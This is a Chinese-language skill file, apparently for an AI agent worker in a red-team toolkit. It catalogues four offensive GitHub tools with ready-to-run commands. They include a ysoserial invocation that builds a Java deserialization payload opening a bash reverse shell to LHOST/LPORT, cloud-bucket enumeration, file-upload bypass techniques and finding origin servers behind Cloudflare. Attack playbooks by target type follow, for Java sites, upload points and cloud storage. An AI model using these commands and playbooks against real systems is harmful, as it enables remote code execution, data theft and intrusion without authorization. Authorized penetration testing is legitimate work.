---
name: github-tools
description: 4 个从 GitHub 拉的专业工具：ysoserial（Java反序列化）、CloudScraper（云存储枚举）、UploadRanger（上传绕过）、CloudPeler（绕Cloudflare）。全部在 redteam/toolkit/github-tools/
whenToUse: 需要 Java 反序列化 RCE、云存储桶枚举、文件上传绕过、找 Cloudflare 真实源站时
role: worker
enabled: true
---

# GitHub 专业工具（4 个）

> 位置：`/Users/robot/Documents/artex-src/redteam/toolkit/github-tools/`

## 1. ysoserial（Java 反序列化，★9094）

```bash
# 生成 payload
java -jar /Users/robot/Documents/artex-src/redteam/toolkit/github-tools/ysoserial/ysoserial-all.jar CommonsCollections6 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' > payload.bin

# 常用链
# CommonsCollections1-7, Jdk7u21, Jdk8u20, URLDNS（探测）, Hibernate1, Spring1
```

## 2. CloudScraper（云存储枚举，★537）

```bash
python3 /Users/robot/Documents/artex-src/redteam/toolkit/github-tools/CloudScraper/CloudScraper.py -u https://TARGET -d 2
# 爬站找 s3.amazonaws.com / windows.net / digitaloceanspaces 等云存储链接
```

## 3. UploadRanger（上传绕过，★270，中文）

```bash
bash /Users/robot/Documents/artex-src/redteam/toolkit/github-tools/UploadRanger/UploadRanger.sh
# 263+ 上传绕过技巧：扩展名/Content-Type/魔数/polyglot/路径绕过
```

## 4. CloudPeler（绕 Cloudflare 找源站，★1579）

```bash
# 需要 PHP 环境；README 说暂时失效，备选
php /Users/robot/Documents/artex-src/redteam/toolkit/github-tools/CloudPeler/crimeflare.php DOMAIN
```

## 上传落点查找方法（补 UploadRanger 的盲区）

上传成功后找落点的 4 个思路：
1. **看上传响应**：响应 JSON 里有没有 `url`/`path`/`file`/`key` 字段
2. **看 profile/详情接口**：如 `/api/profile` 的 `images`/`avatar` 字段
3. **云存储 URL 格式**：
   - GCS：`https://storage.googleapis.com/<bucket>/<path>`
   - S3：`https://<bucket>.s3.amazonaws.com/<path>` 或 `https://s3.amazonaws.com/<bucket>/<path>`
   - 自建 CDN：`https://cdn.DOMAIN/<path>`
4. **目录枚举**：用 ffuf 扫上传目录（如 `/upload/`、`/uploads/`、`/profile/id_card/`）

## 组合打法

- **Java 站**（Spring/Shiro/JBoss）→ ysoserial + jexboss
- **有云存储** → CloudScraper 爬桶 + 直接 `storage.googleapis.com/<bucket>/` 枚举
- **上传点** → UploadRanger 试绕过 → 按上面 4 步找落点
- **CF 后** → CloudPeler 找源站（或 FOFA/Shodan 反查）
